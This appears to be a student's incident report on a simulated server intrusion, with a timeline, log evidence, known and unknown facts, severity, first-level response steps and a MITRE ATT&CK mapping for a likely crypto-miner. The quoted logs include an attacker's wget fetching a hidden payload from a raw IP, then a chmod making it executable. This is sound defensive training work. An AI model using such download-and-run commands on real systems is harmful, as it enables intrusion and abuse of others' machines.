# Incident Report: Garment Shop Server

> Simulated exercise. Sample logs from a training case, not real client data. I used an AI tutor for guidance and to check my wording. The investigation and findings are mine.

## 1. Summary
IP 203.0.113.77 failed to log in as root 3 times. After 43 seconds, the same IP logged in as `shopadmin` on the first attempt. `shopadmin` added a new user, downloaded a hidden file from a raw IP, and gave it permission to run. A process from that file now uses 97.3% CPU, and a cron job runs it every 10 minutes.

## 2. Timeline
- 03:09:12, 03:09:15, 03:09:19: failed login attempts for the root account from 203.0.113.77. All failed because of wrong passwords.
- 03:10:02: after 43 seconds, the same IP logged in as `shopadmin`, successful on the first attempt.
- 03:10:41: `shopadmin` ran `useradd support`. A new user named `support` was added.
- 03:11:50: 69 seconds after the `support` user was added, `shopadmin` ran `wget` to download the hidden file `/tmp/.sysupdate` from 198.51.100.20, over unencrypted http and a raw IP (not a domain name).
- 03:12:10: 20 seconds later, `shopadmin` ran `chmod +x /tmp/.sysupdate`. This gives permission to run the file, but does not run it.

## 3. Evidence
```
03:09:12 sshd: Failed password for root from 203.0.113.77
03:09:15 sshd: Failed password for root from 203.0.113.77
03:09:19 sshd: Failed password for root from 203.0.113.77
03:10:02 sshd: Accepted password for shopadmin from 203.0.113.77
03:10:41 sudo: shopadmin : COMMAND=/usr/sbin/useradd support
03:11:50 sudo: shopadmin : COMMAND=/usr/bin/wget http://198.51.100.20/sysupdate -O /tmp/.sysupdate
03:12:10 sudo: shopadmin : COMMAND=/usr/bin/chmod +x /tmp/.sysupdate
```
- `ps aux`: user `support` runs `/tmp/.sysupdate --pool` at 97.3% CPU, with 412 min 30 sec of CPU time. A normal single process does not use this much CPU.
- `/etc/cron.d/sysupdate`: `support` has scheduled `.sysupdate` to run every 10 minutes.
- `ss`: the process `sysupdate` opened a connection from the server to 198.51.100.20 on port 3333.

## 4. What we know / What we don't know
**We know**
- 203.0.113.77 failed 3 times on root, then logged in as `shopadmin` 43 seconds later from the same IP, successful on the first attempt.
- `shopadmin` ran 3 commands: one added the new user `support`, one downloaded a hidden file `/tmp/.sysupdate` from a raw IP over http, and one gave the file permission to run (but not run it).
- A cron job runs the file every 10 minutes, and the process is using 97.3% CPU.
- The process opened a connection from the server to an external IP.

**We don't know**
- Whether the `shopadmin` login was the real user or an attacker, and if it was an attacker, how he got the password, because it succeeded on the first attempt.
- Who started the process. `chmod` only gives permission to run, so who ran it is not in the logs.
- Who created the cron job.
- Whether the two external IPs belong to the same attacker.
- What is inside the `.sysupdate` file. It is not examined yet.
- Whether the customer redirect issue is related. It cannot be confirmed from these logs, and not until the file is examined.

## 5. Severity: High
Facts: a successful login with sudo rights, a new user created during the incident, an unknown file running at 97.3% CPU with a cron job re-running it, and a connection to an external IP.

## 6. L1 action
- L1 will not turn off the device or the server, or kill the process that is using the most CPU.
- L1 will share the know's and don't-know's with L2 or his senior, and follow their commands.
- L1 will check the reputation of both IPs and `shopadmin`'s earlier login history.

## 7. MITRE ATT&CK mapping
| Event | Tactic |
|---|---|
| 3 failed root logins | Credential Access |
| `shopadmin` login | Initial Access (possible) |
| `useradd support` | Persistence |
| `wget` of the file | Command and Control |
| cron job every 10 minutes | Persistence |
| Hidden file named like a system update | Stealth |
| 97.3% CPU process | Impact (possible) |
